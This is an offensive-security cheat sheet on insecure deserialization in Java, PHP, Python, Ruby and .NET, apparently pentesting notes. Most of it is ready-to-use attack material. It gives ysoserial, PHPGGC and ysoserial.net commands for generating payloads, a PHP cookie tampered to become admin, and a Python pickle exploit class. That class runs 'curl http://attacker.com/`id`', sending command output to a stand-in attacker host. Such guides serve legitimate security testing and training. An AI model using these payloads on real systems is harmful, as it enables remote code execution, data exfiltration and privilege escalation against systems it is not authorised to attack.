# 💀 Insecure Deserialization

## Overview

Deserialization vulnerabilities occur when an application deserializes untrusted data without validation. Attackers can craft malicious serialized objects to achieve RCE, authentication bypass, privilege escalation, or DoS.

---

## Java Deserialization

### Identifying Java Serialized Data

```
Base64: rO0AB...
Hex: AC ED 00 05 (magic bytes)
Content-Type: application/x-java-serialized-object
```

### Generating Payloads with ysoserial

```bash
# List available gadget chains
java -jar ysoserial.jar

# Generate payload (CommonsCollections1 = common in old apps)
java -jar ysoserial.jar CommonsCollections1 "curl http://attacker.com" | base64 -w0

# Common gadget chains to try
CommonsCollections1
CommonsCollections2
CommonsCollections3
CommonsCollections4
CommonsCollections5
CommonsCollections6
Spring1
Spring2
Groovy1
URLDNS  ← Use for blind detection (only DNS lookup)
```

### Blind Detection (DNS via URLDNS)

```bash
java -jar ysoserial.jar URLDNS "http://YOUR.burpcollaborator.net" | base64 -w0
# Send in the serialized data field — check for DNS lookup
```

---

## PHP Deserialization

### PHP Magic Methods (Gadgets)

```php
__wakeup()   // Called on unserialize()
__destruct() // Called when object is destroyed
__toString() // Called when object used as string
```

### Basic PHP Serialized Object

```
O:4:"User":2:{s:4:"name";s:5:"admin";s:4:"role";s:5:"guest";}

# Breakdown:
# O:4   → Object, 4-char class name
# "User" → Class name
# :2    → 2 properties
# s:4:"name" → string key "name"
# s:5:"admin" → string value "admin"
```

### Modifying PHP Serialized Objects

```php
# Original cookie (base64 decoded):
O:4:"User":1:{s:4:"role";s:4:"user";}

# Tampered (become admin):
O:4:"User":1:{s:4:"role";s:5:"admin";}
```

### PHPGGC - PHP Gadget Chains

```bash
# List available chains
php phpggc -l

# Generate payload
php phpggc Laravel/RCE1 system "id" | base64

# Common frameworks with PHP gadget chains
Laravel, Symfony, WordPress, Drupal, Yii, Magento, Zend
```

---

## Python Deserialization (Pickle)

```python
import pickle, os, base64

class Exploit(object):
    def __reduce__(self):
        return (os.system, ('curl http://attacker.com/`id`',))

payload = base64.b64encode(pickle.dumps(Exploit())).decode()
print(payload)
```

---

## Ruby Deserialization (Marshal)

Commonly found in Rails cookie stores when `secret_key_base` is known.

```bash
# Generate Rails cookie with known secret
rails-cookie-generator --secret SECRET_KEY_BASE --command "id"
```

---

## .NET Deserialization

Magic bytes: `AAEAAAD` (base64) or `00 01 00 00 00` (hex)

Tools: **ysoserial.net**

```bash
# Generate payload
ysoserial.exe -f BinaryFormatter -g TypeConfuseDelegate -c "calc.exe"
```

---

## Where to Look

- HTTP cookies (base64 encoded objects)
- Hidden form fields
- `ViewState` (ASP.NET)
- API request bodies (`Content-Type: application/x-java-serialized-object`)
- Cache layers (Redis, Memcached)
- JWT with custom claims
- Database stored blobs

---

## Checklist

- [ ] Identify serialized data in requests (magic bytes, base64 patterns)
- [ ] Determine language/framework (Java, PHP, Python, .NET)
- [ ] Test URLDNS / Collaborator ping for blind detection
- [ ] Try ysoserial / PHPGGC with common gadget chains
- [ ] Check ViewState in ASP.NET apps
- [ ] Look for `__VIEWSTATEGENERATOR` hidden field
- [ ] Fuzz cookie values for deserialization errors

---

## References

- [PortSwigger Deserialization Labs](https://portswigger.net/web-security/deserialization)
- [ysoserial](https://github.com/frohoff/ysoserial)
- [PHPGGC](https://github.com/ambionics/phpggc)
- [PayloadsAllTheThings - Deserialization](https://github.com/swisskyrepo/PayloadsAllTheThings/tree/master/Insecure%20Deserialization)
